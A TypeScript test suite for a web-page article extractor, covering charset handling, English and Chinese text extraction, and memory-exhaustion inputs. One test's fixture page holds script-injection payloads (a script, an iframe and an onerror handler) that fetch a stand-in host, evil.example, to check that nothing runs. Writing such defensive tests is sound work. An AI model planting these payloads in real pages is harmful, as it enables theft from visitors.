import { describe, expect, test } from "vitest";
import { extract, isPage, pageText } from "./extract.ts";

const page = (body: string, title = "A page") =>
  `<!doctype html><html><head><title>${title}</title><meta charset="utf-8"></head><body>${body}</body></html>`;

describe("reading the article out of a page", () => {
  test("only a web page is read: by its type and its first bytes", () => {
    expect(isPage("text/html; charset=utf-8", Buffer.from(page("<p>x</p>")))).toBe(true);
    expect(isPage("application/json", Buffer.from("{}"))).toBe(false);
    expect(isPage("text/html", Buffer.from("Hello"))).toBe(false);
    expect(isPage("text/html", Buffer.from("%PDF-1.7"))).toBe(false);
  });

  test("text in its own charset", () => {
    const gbk = Buffer.from([0xc4, 0xe3, 0xba, 0xc3]);
    expect(pageText("text/html; charset=gbk", gbk)).toBe("你好");
    expect(pageText("text/html", Buffer.from('<meta charset="utf-8">中文'))).toContain("中文");
  });

  test("an article, English and Chinese, with nothing extraction tried to fetch", async () => {
    const words = Array.from({ length: 80 }, (_, i) => `word${i}`).join(" ");
    const got = await extract({
      url: "https://example.com/post",
      html: page(
        `<nav>Home About</nav><article><h1>Hamsters</h1><p>${words}</p><p>仓鼠是一种可爱的小动物，喜欢在夜里跑轮子。${"它们很可爱。".repeat(20)}</p></article><footer>Footer</footer>`,
        "Hamsters",
      ),
    });
    expect(got.ok).toBe(true);
    if (!got.ok) return;
    expect(got.title).toBe("Hamsters");
    expect(got.content).toContain("word79");
    expect(got.content).toContain("仓鼠");
    expect(got.tried).toEqual([]);
  }, 30_000);

  test("a hostile page: its scripts never run, and it reaches nothing", async () => {
    const got = await extract({
      url: "https://example.com/bad",
      html: page(
        `<script>fetch("https://evil.example/steal"); globalThis.ran = true;</script>
         <iframe src="https://evil.example/frame"></iframe>
         <img src="https://evil.example/pixel.gif" onerror="fetch('https://evil.example/x')">
         <article><p>${"Plain words here. ".repeat(40)}</p></article>`,
      ),
    });
    expect(got.tried).toEqual([]);
    if (got.ok) expect(got.content).not.toMatch(/<script|onerror|<iframe/i);
  }, 30_000);

  // In a process of its own: a worker thread past its memory limit could end this whole process, as
  // it ended the server (25 December 2026). Each of these did, on macOS, before.
  test.each([
    ["two megabytes of open paragraphs", "<p>a", 2],
    ["three megabytes of open paragraphs", "<p>a", 3],
    ["nine megabytes of bold letters", "<b>a</b>", 9],
    ["a megabyte of open brackets", "<", 1],
  ])(
    "a page that takes all the memory it may is refused, and this process lives: %s",
    async (_, piece, mb) => {
      const got = await extract({
        url: "https://example.com/huge",
        html: page(piece.repeat((mb * 1024 * 1024) / piece.length)),
      });
      expect(got).toEqual({ ok: false, message: expect.any(String), tried: [] });
      expect(
        (await extract({ url: "https://example.com/", html: page("<p>Still here.</p>") })).ok,
      ).toBe(true);
    },
    60_000,
  );
});
